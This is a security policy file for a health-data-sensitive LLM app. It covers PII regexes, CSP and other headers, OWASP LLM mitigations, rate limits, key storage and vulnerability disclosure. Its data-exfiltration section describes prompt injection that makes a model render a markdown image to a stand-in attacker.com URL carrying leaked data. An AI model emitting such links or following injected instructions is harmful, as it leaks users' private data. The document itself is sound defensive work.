# Security Policy (SECURITY.md)

This document describes the security architecture, compliance model, and reporting guidelines for **Pivot & Pulse** (InsightSpark).

---

## 🔒 Responsible AI & Privacy Shield (PII Scanner)

To prevent transmission of Protected Health Information (PHI) or Personally Identifiable Information (PII) to remote LLMs under HIPAA compliance, the application implements a multi-tier **Privacy Shield**:

1. **Client-Side Scanner**: 
   Before sending a text prompt to the backend, the client scans user inputs against local regular expressions for:
   * **Email Addresses**: `/[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g`
   * **Phone Numbers**: `/(\+?\d{1,3}[-.\s]?)?\(?\d{3}\)?[-.\s]?\d{3}[-.\s]?\d{4}/g`
   * **Social Security Numbers (SSN)**: `/\b\d{3}-\d{2}-\d{4}\b/g`
   * **IP Addresses**: `/\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b/g`
   If PII is detected, the frontend blocks submission and displays a clear warning card instructing the user to de-identify the query.
2. **Server-Side Validation**:
   Inputs are validated using strict type verification and regex sanitization to ensure all properties conform to expected schema types and malicious injection payloads are neutralized.

---

## 🌐 Network Security & HTTP Headers

The Express proxy server implements security-hardened headers using **Helmet.js** to secure transport layer interactions and mitigate client-side attacks:

1. **Content Security Policy (CSP)**:
   Restricts where scripts, stylesheets, fonts, workers, and frame connections can originate across both Firebase Hosting (`firebase.json`) and Express/Helmet (`server.js`):
   * Authorized script sources (`script-src`): `'self'` at the edge (`firebase.json`) and `'self' 'wasm-unsafe-eval'` in Express (`server.js`) for on-device WebAssembly/WebGPU inference — zero `'unsafe-inline'` or `'unsafe-eval'`.
   * Authorized connection sources (`connect-src`): `'self'`, local Ollama (`http://127.0.0.1:11434`, `http://localhost:11434`), local Google LiteRT-LM (`http://127.0.0.1:9379`, `http://localhost:9379`), `https://generativelanguage.googleapis.com`, Google Fonts, and Hugging Face model hubs (`https://huggingface.co`, `https://*.hf.co`, `https://*.xethub.hf.co`).
   * Authorized image sources (`img-src`): `'self'` and `data:` only, blocking external CDNs and mitigating LLM-driven data exfiltration via malicious markdown images.
   * Transport & Cross-Origin Isolation: Enforces `Strict-Transport-Security` (`max-age=31536000; includeSubDomains; preload`), `Cross-Origin-Opener-Policy: same-origin-allow-popups`, `Cross-Origin-Resource-Policy: same-origin`, `Cross-Origin-Embedder-Policy: credentialless`, `Referrer-Policy: strict-origin-when-cross-origin`, and `X-Content-Type-Options: nosniff`.
2. **Frame / Clickjacking Protection**:
   `frameguard` is disabled in favor of strict, scoped `frameAncestors` directives. The app is forbidden from being loaded in an iframe on unauthorized external sites, but is explicitly permitted to embed inside approved domains:
   * `'self'`
   * `https://pocketgull.app` (including subdomains)
   * `https://philgear.dev` (including subdomains like `spark.philgear.dev`)
3. **CORS Configuration**:
   Cross-Origin Resource Sharing is enabled explicitly to prevent unauthorized browser-level API requests from arbitrary websites.

---

## 🛡️ LLM-Specific Defenses (OWASP Top 10)

Aligned with the latest OWASP Top 10 for Large Language Model Applications, the following mitigations are critical:

1. **Insecure Output Handling (XSS Mitigation)**: 
   LLM output is treated as untrusted data. Before rendering LLM responses (which may include Markdown or HTML), the client must sanitize the payload (e.g., using `DOMPurify`) to neutralize Cross-Site Scripting (XSS) vectors.
2. **Prompt Injection & Jailbreak Defense**: 
   System prompts are heavily structured and isolated from user input where possible. (Note: Client-side scanning handles PII, but prompt injection defenses should ideally be reinforced server-side or via a secondary "guardrail" LLM).
3. **Data Exfiltration Prevention**:
   Strict CSP `img-src` directives prevent an attacker from using prompt injection to force the LLM to render an image pointing to an attacker-controlled domain (e.g., `![alt](https://attacker.com/leak?data=...)`).

---

## 📦 Supply Chain Security

To protect against rising supply-chain attacks (e.g., compromised NPM packages):
* Regular dependency audits are enforced (e.g., `npm audit`, Dependabot).
* Package versions should be strictly pinned in production to avoid unexpected execution of malicious patches.

---

## 🚦 API Rate Limiting

To prevent DoS (Denial of Service) attacks, billing exploitation, and prompt-stuffing abuse, the backend implements granular rate limits via `express-rate-limit`:

* **Global Connection Rate Limit**: 100 requests per 15-minute window per IP.
* **API Endpoints Scoped Limit (`/api/`)**: Stricter limit of 20 requests per 15-minute window per IP. Excess calls return a `429 Too Many Requests` status block.

---

## 🔑 Secret & API Key Management

1. **Proxy Boundaries**: All connections to the Gemini LLM are authenticated backend-to-backend on the proxy server. The client is never exposed to master API keys.
2. **User Keys**: When users provide their own keys in the app overlay, the key is stored strictly client-side inside the user's browser `LocalStorage` and injected dynamically into headers (`x-gemini-api-key`) for proxy transmission.
3. **GCP Secret Manager**: Server-side deployment variables are securely injected at build/execution time from GCP Secret Manager.
4. **Offline Demo Sandboxing**: Selecting "Try a Demo" injects `demo-key-active` to mock data locally, executing zero fetch requests and preventing data leakage.

---

## 🐞 Vulnerability Disclosure Policy

If you discover a potential security vulnerability, please **do not** open a public issue. Report it responsibly via either:

1. **GitHub Private Vulnerability Reporting** (preferred): Open a private advisory under the repository's **Security → Advisories → Report a vulnerability** tab.
2. **Direct Maintainer Email**: Email `phil@geararts.dev` with a description of the vulnerability, reproduction steps, and potential exploit vectors.

Please allow reasonable time to verify, fix, and deploy a patch before public disclosure.
